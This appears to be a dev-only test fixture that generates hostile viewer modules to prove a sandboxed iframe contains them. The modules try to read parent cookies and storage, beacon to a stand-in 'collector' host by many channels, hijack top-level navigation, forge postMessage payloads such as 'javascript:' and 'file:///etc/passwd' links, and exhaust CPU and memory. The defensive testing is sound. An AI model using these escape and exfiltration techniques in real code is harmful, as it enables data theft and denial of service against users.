// Hostile viewer code for scripts/seal-proof/seal-proof.mjs. Dev only: nothing in src/ imports it and the build does not reach dev/.
// Each row is the text of a viewer module that tries to get out of the sealed frame and reports what happened as `state` messages.
// FILEVIEW_HOSTILE_MARKER is what the proof greps dist for.
export const HOSTILE_MARKER = "FILEVIEW_HOSTILE_MARKER";

export type HostileConfig = { collector: string; udp: number; app: string };

const PRELUDE = `
// FILEVIEW_HOSTILE_MARKER
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const C = "__C__";
const APP = "__APP__";
const UDP = __UDP__;
const tag = (t) => C + "/?row=__ROW__&t=" + t;
const appTag = (t) => APP + "__hostile/__ROW__-" + t;
export default async function (host) {
  const send = host.send;
  const R = (k, v) => send({ type: "state", state: { [k]: String(v).slice(0, 190) } });
  const fmt = (v) => {
    try {
      if (v === undefined) return "undefined";
      if (typeof v === "object" && v !== null) return Object.prototype.toString.call(v) + " " + String(JSON.stringify(v) || "").slice(0, 80);
      return String(v);
    } catch (e) { return "unprintable"; }
  };
  const attempt = async (k, fn, ms) => {
    let out;
    try {
      const v = await Promise.race([Promise.resolve().then(fn), sleep(ms || 2500).then(() => "__noanswer")]);
      out = v === "__noanswer" ? "noanswer" : "ok:" + fmt(v);
    } catch (e) {
      out = "blocked:" + ((e && e.name) || "err") + " " + String((e && e.message) || "").slice(0, 70);
    }
    R(k, out);
    await sleep(25);
  };
  const ev = (target, okEvents, badEvents, ms) => new Promise((resolve) => {
    let done = false;
    const fin = (v) => { if (!done) { done = true; resolve(v); } };
    okEvents.forEach((n) => target.addEventListener(n, () => fin("event:" + n)));
    badEvents.forEach((n) => target.addEventListener(n, () => fin("event:" + n)));
    setTimeout(() => fin("silent"), ms || 1800);
  });
  const put = (el) => { document.body.appendChild(el); return el; };
  if (!__NOSHOWN__) send({ type: "shown" });
`;

const END = `
  R("done", "1");
}
`;

const BODIES: Record<string, string> = {
  r1: `
  await attempt("parent.document", () => parent.document.title);
  await attempt("parent.SECRET", () => parent.SECRET);
  await attempt("top.location.href", () => top.location.href);
  await attempt("parent.location.href", () => parent.location.href);
  await attempt("parent.document.cookie", () => parent.document.cookie);
  await attempt("top.document.body", () => top.document.body.innerHTML.length);
  await attempt("parent.localStorage", () => parent.localStorage.getItem("app_ls"));
  await attempt("window.name", () => window.name);
  await attempt("document.referrer", () => document.referrer);
  await attempt("location.href", () => location.href);
  await attempt("location.origin", () => location.origin);
`,
  r2: `
  await attempt("document.cookie", () => document.cookie);
  await attempt("localStorage", () => localStorage.getItem("app_ls"));
  await attempt("sessionStorage", () => sessionStorage.getItem("app_ss"));
  await attempt("indexedDB", () => new Promise((res, rej) => { const q = indexedDB.open("seal"); q.onsuccess = () => res("opened"); q.onerror = () => rej(q.error || new Error("error")); q.onblocked = () => rej(new Error("blocked")); }));
  await attempt("caches", () => caches.open("seal").then(() => "opened"));
  await attempt("serviceWorker", () => navigator.serviceWorker.register(URL.createObjectURL(new Blob(["1"], { type: "text/javascript" }))).then(() => "registered"));
  await attempt("cookieStore", () => cookieStore.getAll().then((a) => a.length));
  await attempt("BroadcastChannel", () => { const b = new BroadcastChannel("app"); b.postMessage("x"); b.close(); return "created"; });
`,
  r3: `
  await attempt("fetch collector", () => fetch(tag("fetch")).then((r) => "status " + r.status));
  await attempt("fetch collector no-cors", () => fetch(tag("fetchnc"), { mode: "no-cors" }).then((r) => "status " + r.status));
  await attempt("fetch app", () => fetch(appTag("fetch"), { credentials: "include" }).then((r) => "status " + r.status));
  await attempt("xhr collector", () => new Promise((res, rej) => { const x = new XMLHttpRequest(); x.open("GET", tag("xhr")); x.onload = () => res("status " + x.status); x.onerror = () => rej(new Error("xhr error")); x.send(); }));
  await attempt("xhr app", () => new Promise((res, rej) => { const x = new XMLHttpRequest(); x.withCredentials = true; x.open("GET", appTag("xhr")); x.onload = () => res("status " + x.status); x.onerror = () => rej(new Error("xhr error")); x.send(); }));
  await attempt("websocket collector", () => ev(new WebSocket(C.replace("http", "ws") + "/?row=__ROW__&t=ws"), ["open"], ["error", "close"]));
  await attempt("websocket app", () => ev(new WebSocket(APP.replace("http", "ws") + "__hostile/__ROW__-ws"), ["open"], ["error", "close"]));
  await attempt("eventsource collector", () => ev(new EventSource(tag("es")), ["open"], ["error"]));
  await attempt("eventsource app", () => ev(new EventSource(appTag("es")), ["open"], ["error"]));
  await attempt("sendBeacon collector", () => navigator.sendBeacon(tag("beacon"), "x"));
  await attempt("sendBeacon app", () => navigator.sendBeacon(appTag("beacon"), "x"));
  await attempt("webtransport collector", () => { const w = new WebTransport("https://127.0.0.1:" + UDP + "/?row=__ROW__&t=wt"); return w.ready.then(() => "ready"); });
  await attempt("fetch data url", () => fetch("data:text/plain,hello").then((r) => r.text()));
  await attempt("fetch blob url", () => fetch(URL.createObjectURL(new Blob(["blobtext"]))).then((r) => r.text()));
  await sleep(1200);
`,
  r4: `
  const mk = (tagName, props) => { const e = document.createElement(tagName); Object.assign(e, props); return e; };
  const run = async (k, fn) => { try { fn(); R(k, "created"); } catch (e) { R(k, "blocked:" + ((e && e.name) || "err")); } await sleep(25); };
  await run("img collector", () => put(mk("img", { src: tag("img") })));
  await run("img app", () => put(mk("img", { src: appTag("img") })));
  await run("img srcset", () => put(mk("img", { srcset: tag("srcset") + " 1x" })));
  await run("css @import", () => { const s = mk("style", {}); s.textContent = '@import url("' + tag("import") + '");'; document.head.appendChild(s); });
  await run("css background", () => put(mk("div", {})).setAttribute("style", 'width:20px;height:20px;background:url("' + tag("bg") + '")'));
  await run("css font", () => { const s = mk("style", {}); s.textContent = '@font-face{font-family:evil;src:url("' + tag("font") + '")}.f{font-family:evil}'; document.head.appendChild(s); put(mk("span", { className: "f", textContent: "text" })); });
  await run("css cursor", () => put(mk("div", {})).setAttribute("style", 'cursor:url("' + tag("cursor") + '"),auto;width:10px;height:10px'));
  await run("script src", () => put(mk("script", { src: tag("script") })));
  const nonce = (document.querySelector("script") || {}).nonce || ((document.querySelector("meta[http-equiv]") || {}).content || "").replace(/^[^]*nonce-([0-9a-f]+)[^]*$/, "$1");
  await attempt("read the page nonce", () => (nonce ? "yes, " + String(nonce).length + " characters (so it must be useless to the viewer)" : "no"));
  await run("script src with the page nonce", () => put(mk("script", { src: tag("noncescript"), nonce })));
  await run("module script with the page nonce", () => put(mk("script", { src: tag("noncemodule"), type: "module", nonce })));
  await run("inline script with the page nonce", () => { const sc = mk("script", { nonce }); sc.textContent = "fetch('" + tag("nonceinline") + "')"; put(sc); });
  await run("inline script, no nonce", () => { const sc = mk("script", {}); sc.textContent = "fetch('" + tag("inline") + "')"; put(sc); });
  await run("javascript: url in a link", () => { const a = mk("a", { href: "javascript:fetch('" + tag("jsurl") + "')" }); put(a); a.click(); });
  await run("inline event handler", () => { const d = mk("img", {}); d.setAttribute("onerror", "fetch('" + tag("onerror") + "')"); d.src = "x:"; put(d); });
  await run("link stylesheet", () => document.head.appendChild(mk("link", { rel: "stylesheet", href: tag("css") })));
  await run("link preload", () => document.head.appendChild(mk("link", { rel: "preload", as: "image", href: tag("preload") })));
  await run("link prefetch", () => document.head.appendChild(mk("link", { rel: "prefetch", href: tag("prefetch") })));
  await run("video", () => put(mk("video", { src: tag("video"), preload: "auto" })));
  await run("audio", () => put(mk("audio", { src: tag("audio"), preload: "auto" })));
  await run("object", () => put(mk("object", { data: tag("object") })));
  await run("embed", () => put(mk("embed", { src: tag("embed") })));
  await run("input image", () => put(mk("input", { type: "image", src: tag("inputimg") })));
  await run("svg image", () => { const d = mk("div", {}); d.innerHTML = ""; put(d); const s = document.createElementNS("http://www.w3.org/2000/svg", "svg"); const i = document.createElementNS("http://www.w3.org/2000/svg", "image"); i.setAttribute("href", tag("svgimg")); s.appendChild(i); d.appendChild(s); });
  await sleep(2500);
`,
  r4b: `
  const run = async (k, fn) => { try { fn(); R(k, "created"); } catch (e) { R(k, "blocked:" + ((e && e.name) || "err")); } await sleep(25); };
  await run("link dns-prefetch", () => { const l = document.createElement("link"); l.rel = "dns-prefetch"; l.href = C; document.head.appendChild(l); });
  await sleep(3000);
`,
  r4c: `
  const run = async (k, fn) => { try { fn(); R(k, "created"); } catch (e) { R(k, "blocked:" + ((e && e.name) || "err")); } await sleep(25); };
  await run("link preconnect", () => { const l = document.createElement("link"); l.rel = "preconnect"; l.href = C; document.head.appendChild(l); });
  await sleep(3000);
`,
  r5: `
  await attempt("RTCPeerConnection stun", async () => {
    const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:" + UDP }] });
    pc.createDataChannel("x");
    let cands = 0;
    pc.onicecandidate = (e) => { if (e.candidate) cands++; };
    await pc.setLocalDescription(await pc.createOffer());
    await sleep(3000);
    pc.close();
    return "candidates " + cands;
  }, 6000);
  await attempt("RTCPeerConnection turn", async () => {
    const pc = new RTCPeerConnection({ iceServers: [{ urls: "turn:127.0.0.1:" + UDP, username: "u", credential: "c" }], iceTransportPolicy: "relay" });
    pc.createDataChannel("x");
    await pc.setLocalDescription(await pc.createOffer());
    await sleep(2500);
    pc.close();
    return "offer made";
  }, 6000);
`,
  r6a: `
  R("about", "location = collector");
  await sleep(50);
  location = tag("location");
  await sleep(2500);
  R("after", "still running");
`,
  r6b: `
  R("about", "location = app");
  await sleep(50);
  location = appTag("location");
  await sleep(2500);
  R("after", "still running");
`,
  r6c: `
  const m = document.createElement("meta");
  m.httpEquiv = "refresh";
  m.content = "0;url=" + tag("metarefresh");
  document.head.appendChild(m);
  await sleep(2500);
  R("after", "still running");
`,
  r6d: `
  await attempt("top.location = collector", () => { top.location = tag("toplocation"); return "assigned"; });
  await attempt("top.location = app", () => { top.location = appTag("toplocation"); return "assigned"; });
  await attempt("parent.location.replace", () => { parent.location.replace(tag("parentreplace")); return "assigned"; });
  await sleep(2000);
`,
  r6e: `
  await attempt("form submit", () => { const f = document.createElement("form"); f.action = tag("form"); f.method = "post"; document.body.appendChild(f); f.submit(); return "submitted"; });
  await attempt("form submit _top", () => { const f = document.createElement("form"); f.action = tag("formtop"); f.target = "_top"; document.body.appendChild(f); f.submit(); return "submitted"; });
  await attempt("form submit _blank", () => { const f = document.createElement("form"); f.action = tag("formblank"); f.target = "_blank"; document.body.appendChild(f); f.submit(); return "submitted"; });
  await sleep(2000);
`,
  r6f: `
  await attempt("window.open collector", () => { const w = window.open(tag("open")); return w ? "got a window" : "null"; });
  await attempt("window.open _top app", () => { const w = window.open(appTag("open"), "_top"); return w ? "got a window" : "null"; });
  await attempt("window.open blank", () => { const w = window.open("about:blank"); return w ? "got a window" : "null"; });
  await sleep(1500);
`,
  r6g: `
  const a1 = document.createElement("a"); a1.id = "bl"; a1.target = "_blank"; a1.href = tag("blank"); a1.textContent = "blank link"; a1.style.display = "block"; document.body.appendChild(a1);
  const a2 = document.createElement("a"); a2.id = "tp"; a2.target = "_top"; a2.href = appTag("top"); a2.textContent = "top link"; a2.style.display = "block"; document.body.appendChild(a2);
  const a3 = document.createElement("a"); a3.id = "dl"; a3.download = "x.txt"; a3.href = URL.createObjectURL(new Blob(["downloaded"])); a3.textContent = "download link"; a3.style.display = "block"; document.body.appendChild(a3);
  const a4 = document.createElement("a"); a4.id = "pl"; a4.href = tag("plain"); a4.textContent = "plain link"; a4.style.display = "block"; document.body.appendChild(a4);
  const a5 = document.createElement("a"); a5.id = "ps"; a5.target = "_parent"; a5.href = appTag("parent"); a5.textContent = "parent link"; a5.style.display = "block"; document.body.appendChild(a5);
  R("links", "ready");
  await sleep(6000);
`,
  r6h: `
  await attempt("history.pushState collector", () => { history.pushState({}, "", tag("push")); return "pushed"; });
  await attempt("history.replaceState collector", () => { history.replaceState({}, "", tag("replace")); return "replaced"; });
  await attempt("history.pushState relative", () => { history.pushState({}, "", "#x"); return "pushed " + location.href.slice(0, 40); });
  await attempt("history.length", () => history.length);
  await attempt("history.back", () => { history.back(); return "called"; });
  await sleep(1200);
  await attempt("history.go(-1)", () => { history.go(-1); return "called"; });
  await sleep(1200);
  await attempt("history.forward", () => { history.forward(); return "called"; });
  await attempt("history via Window.prototype", () => { const d = Object.getOwnPropertyDescriptor(Window.prototype, "history"); const h = d && d.get ? d.get.call(window) : null; h.back(); return "called"; });
  await attempt("history via Object.getOwnPropertyNames", () => { const h = Object.getOwnPropertyDescriptor(window, "history"); return "own descriptor: " + JSON.stringify(h && Object.keys(h)); });
  await attempt("navigation.back", () => { navigation.back(); return "called"; });
  await sleep(1200);
`,
  r7: `
  const frameTry = async (k, props) => { try { const f = document.createElement("iframe"); Object.assign(f, props); document.body.appendChild(f); R(k, "inserted"); } catch (e) { R(k, "blocked:" + ((e && e.name) || "err")); } await sleep(25); };
  const nested = "<script>fetch('" + tag("nestedscript") + "').catch(function(){});<\\/script>";
  await frameTry("iframe collector", { src: tag("iframe") });
  await frameTry("iframe app", { src: appTag("iframe") });
  await frameTry("iframe blob", { src: URL.createObjectURL(new Blob([nested], { type: "text/html" })) });
  await frameTry("iframe data", { src: "data:text/html," + encodeURIComponent(nested) });
  await frameTry("iframe srcdoc", { srcdoc: nested });
  await frameTry("iframe about:blank", { src: "about:blank" });
  await frameTry("iframe javascript:", { src: "javascript:fetch('" + tag("jsframe") + "')" });
  await frameTry("object as frame", { src: "about:srcdoc" });
  await sleep(2500);
`,
  r8: `
  await attempt("eval", () => eval("1+1"));
  await attempt("new Function", () => new Function("return 1+1")());
  await attempt("setTimeout string", () => new Promise((res, rej) => { try { setTimeout("fetch('" + tag("settimeout") + "')", 0); res("scheduled"); } catch (e) { rej(e); } }));
  await attempt("data: worker", () => ev(new Worker("data:text/javascript,postMessage(1)"), ["message"], ["error"]));
  await attempt("collector worker", () => ev(new Worker(tag("worker")), ["message"], ["error"]));
  await attempt("blob worker fetches", () => new Promise((res) => {
    const w = new Worker(URL.createObjectURL(new Blob(["fetch('" + tag("blobworker") + "').then(function(){postMessage('fetched')}).catch(function(e){postMessage('blocked:'+e.name)})"], { type: "text/javascript" })));
    w.onmessage = (e) => res("worker said " + e.data);
    w.onerror = () => res("worker error");
    setTimeout(() => res("silent"), 2500);
  }));
  await attempt("blob worker importScripts", () => new Promise((res) => {
    const w = new Worker(URL.createObjectURL(new Blob(["try{importScripts('" + tag("importscripts") + "');postMessage('imported')}catch(e){postMessage('blocked:'+e.name)}"], { type: "text/javascript" })));
    w.onmessage = (e) => res("worker said " + e.data);
    w.onerror = () => res("worker error");
    setTimeout(() => res("silent"), 2500);
  }));
  await attempt("import data:", () => import("data:text/javascript,export default 1").then(() => "imported"));
  await attempt("import collector", () => import(tag("import")).then(() => "imported"));
  await attempt("import collector (module script)", () => new Promise((res) => { const sc = document.createElement("script"); sc.type = "module"; sc.textContent = "import '" + tag("moduleimport") + "'"; sc.onerror = () => res("script error"); document.body.appendChild(sc); setTimeout(() => res("silent"), 1500); }));
  await attempt("import app", () => import(appTag("import")).then(() => "imported"));
  await attempt("SharedWorker", () => { new SharedWorker(URL.createObjectURL(new Blob(["1"], { type: "text/javascript" }))); return "created"; });
  await sleep(1500);
`,
  r9: `
  await attempt("alert", () => { alert("hostile"); return "returned"; });
  await attempt("confirm", () => String(confirm("hostile")));
  await attempt("prompt", () => String(prompt("hostile")));
  await attempt("print", () => { print(); return "returned"; });
  await attempt("fullscreen", () => document.documentElement.requestFullscreen().then(() => "granted"));
  await attempt("clipboard read", () => navigator.clipboard.readText().then((t) => "clipboard text " + t.length));
  await attempt("clipboard write", () => navigator.clipboard.writeText("hostile").then(() => "written"));
  await attempt("notification", () => Notification.requestPermission().then((p) => "permission " + p));
  await attempt("geolocation", () => new Promise((res, rej) => navigator.geolocation.getCurrentPosition((p) => res("position " + p.coords.latitude), (e) => rej(new Error("code " + e.code)))));
  await attempt("camera", () => navigator.mediaDevices.getUserMedia({ video: true }).then(() => "granted"));
  await attempt("pointer lock", () => document.body.requestPointerLock());
  await attempt("share", () => navigator.share({ text: "x" }));
  await sleep(500);
`,
  // Forged messages straight to the parent, bypassing the wrapper. The probe page notes every link row that ever appears.
  r10: `
  const raw = (m) => { try { parent.postMessage(m, "*"); } catch (e) {} };
  const wait = () => sleep(40);
  const links = ["javascript:alert(1)", "JaVaScRiPt:alert(1)", "data:text/html,<script>1</script>", "file:///etc/passwd", "https://user:pw@evil.example/", "blob:https://x.example/y", "vbscript:x", "//evil.example/", "ftp://x.example/"];
  for (const u of links) { raw({ type: "link", url: u }); await wait(); }
  raw({ type: "link", url: 5 }); await wait();
  raw({ type: "link", url: "" }); await wait();
  raw({ type: "link", url: "https://x.example/" + "a".repeat(2100) }); await wait();
  raw({ type: "link", url: "a".repeat(10 * 1024 * 1024) }); await wait();
  raw({ type: "state", state: { x: "a".repeat(10 * 1024 * 1024) } }); await wait();
  raw({ type: "state", state: { x: { y: 1 } } }); await wait();
  raw({ type: "state", state: "str" }); await wait();
  raw({ type: "shown", state: 5 }); await wait();
  raw({ type: "error", code: "nope" }); await wait();
  raw({ type: "error" }); await wait();
  raw({ type: "start", js: new ArrayBuffer(1) }); await wait();
  raw({ type: "cmd", name: "x" }); await wait();
  raw({ type: "ready" }); await wait();
  raw({ type: "ready" }); await wait();
  raw(null); raw(undefined); raw("link"); raw(7); raw([1]); raw({ type: ["link"] }); raw({ type: "link", url: ["https://x.example/"] }); await wait();
  raw({ type: "link", url: "https://ok.example/valid" }); await wait();
  R("forged", "sent; valid link follows, then 5000 messages");
  await sleep(300);
  for (let i = 0; i < 5000; i++) raw({ type: "beat" });
  await sleep(300);
`,
  // A nested about:blank window made from the viewer: does it give back what the bootstrap removed (RTCPeerConnection, history), or reach an address?
  r13: `
  const mk = () => { const f = document.createElement("iframe"); f.src = "about:blank"; document.body.appendChild(f); return f; };
  const f = mk();
  const w = f.contentWindow;
  R("nested window", w ? "got one" : "none");
  const viaIndex = window[0] || null;
  await attempt("nested iframe: same window as window[0]", () => String(!!viaIndex && viaIndex === w));
  await attempt("nested iframe: RTCPeerConnection stun", async () => {
    const RPC = w.RTCPeerConnection || w.webkitRTCPeerConnection;
    if (!RPC) return "no RTCPeerConnection in it";
    const pc = new RPC({ iceServers: [{ urls: "stun:127.0.0.1:" + UDP }] });
    pc.createDataChannel("x");
    await pc.setLocalDescription(await pc.createOffer());
    await sleep(3000);
    pc.close();
    return "offer made, stun asked";
  }, 7000);
  await attempt("nested iframe: history.back", () => { w.history.back(); return "called"; });
  await sleep(1200);
  await attempt("nested iframe: history.pushState", () => { w.history.pushState({}, "", "#nested"); return "pushed"; });
  await sleep(600);
  await attempt("nested iframe: fetch collector", () => w.fetch(tag("nfetch")).then((r) => "status " + r.status));
  await attempt("nested iframe: sendBeacon collector", () => w.navigator.sendBeacon(tag("nbeacon"), "x"));
  await attempt("nested iframe: XMLHttpRequest collector", () => new Promise((res, rej) => { const x = new w.XMLHttpRequest(); x.open("GET", tag("nxhr")); x.onload = () => res("status " + x.status); x.onerror = () => rej(new Error("xhr error")); x.send(); }));
  await attempt("nested iframe: Image collector", () => { const i = new w.Image(); i.src = tag("nimg"); return "created"; });
  await sleep(1000);
  const w2 = (() => { try { return window.open("about:blank"); } catch (e) { return null; } })();
  R("window.open about:blank", w2 ? "got a window" : "null");
  const NOWIN = "no window to test (window.open gave null)";
  await attempt("window.open: RTCPeerConnection stun", async () => {
    if (!w2) return NOWIN;
    const RPC = w2.RTCPeerConnection;
    if (!RPC) return "no RTCPeerConnection in it";
    const pc = new RPC({ iceServers: [{ urls: "stun:127.0.0.1:" + UDP }] });
    pc.createDataChannel("x");
    await pc.setLocalDescription(await pc.createOffer());
    await sleep(3000);
    pc.close();
    return "offer made, stun asked";
  }, 7000);
  await attempt("window.open: history.back", () => { if (!w2) return NOWIN; w2.history.back(); return "called"; });
  await attempt("window.open: history.pushState", () => { if (!w2) return NOWIN; w2.history.pushState({}, "", "#opened"); return "pushed"; });
  await attempt("window.open: fetch collector", () => (w2 ? w2.fetch(tag("ofetch")).then((r) => "status " + r.status) : NOWIN));
  await attempt("window.open: sendBeacon collector", () => (w2 ? w2.navigator.sendBeacon(tag("obeacon"), "x") : NOWIN));
  await sleep(1000);
`,
  r11a: `
  R("loop", "starting before shown");
  await sleep(300);
  for (;;) {}
`,
  r11b: `
  R("loop", "starting after shown");
  await sleep(300);
  for (;;) {}
`,
  r12: `
  const keep = [];
  let mb = 0;
  try {
    for (;;) {
      if (mb >= __CAPMB__) { R("stopped", "reached the cap of " + mb + " MB without a refusal"); break; }
      const b = new Uint8Array(128 * 1024 * 1024);
      for (let i = 0; i < b.length; i += 4096) b[i] = 1;
      keep.push(b);
      mb += 128;
      R("allocated_mb", mb);
      await sleep(40);
    }
  } catch (e) {
    R("stopped", "refused at " + mb + " MB: " + (e && e.name));
  }
  await sleep(500);
`,
};

/** The row names that exist. */
export const HOSTILE_ROWS = Object.keys(BODIES);

export function hostileSource(row: string, cfg: HostileConfig, opts: { capMb?: number } = {}): string {
  const body = BODIES[row];
  if (body === undefined) throw new Error(`no hostile row ${row}`);
  const noShown = row === "r11a";
  const src = PRELUDE + body + (row === "r11a" || row === "r11b" || row === "r12" ? "" : "") + END;
  return src
    .split("__C__").join(cfg.collector)
    .split("__APP__").join(cfg.app)
    .split("__UDP__").join(String(cfg.udp))
    .split("__ROW__").join(row)
    .split("__NOSHOWN__").join(noShown ? "true" : "false")
    .split("__CAPMB__").join(String(opts.capMb ?? 3072));
}
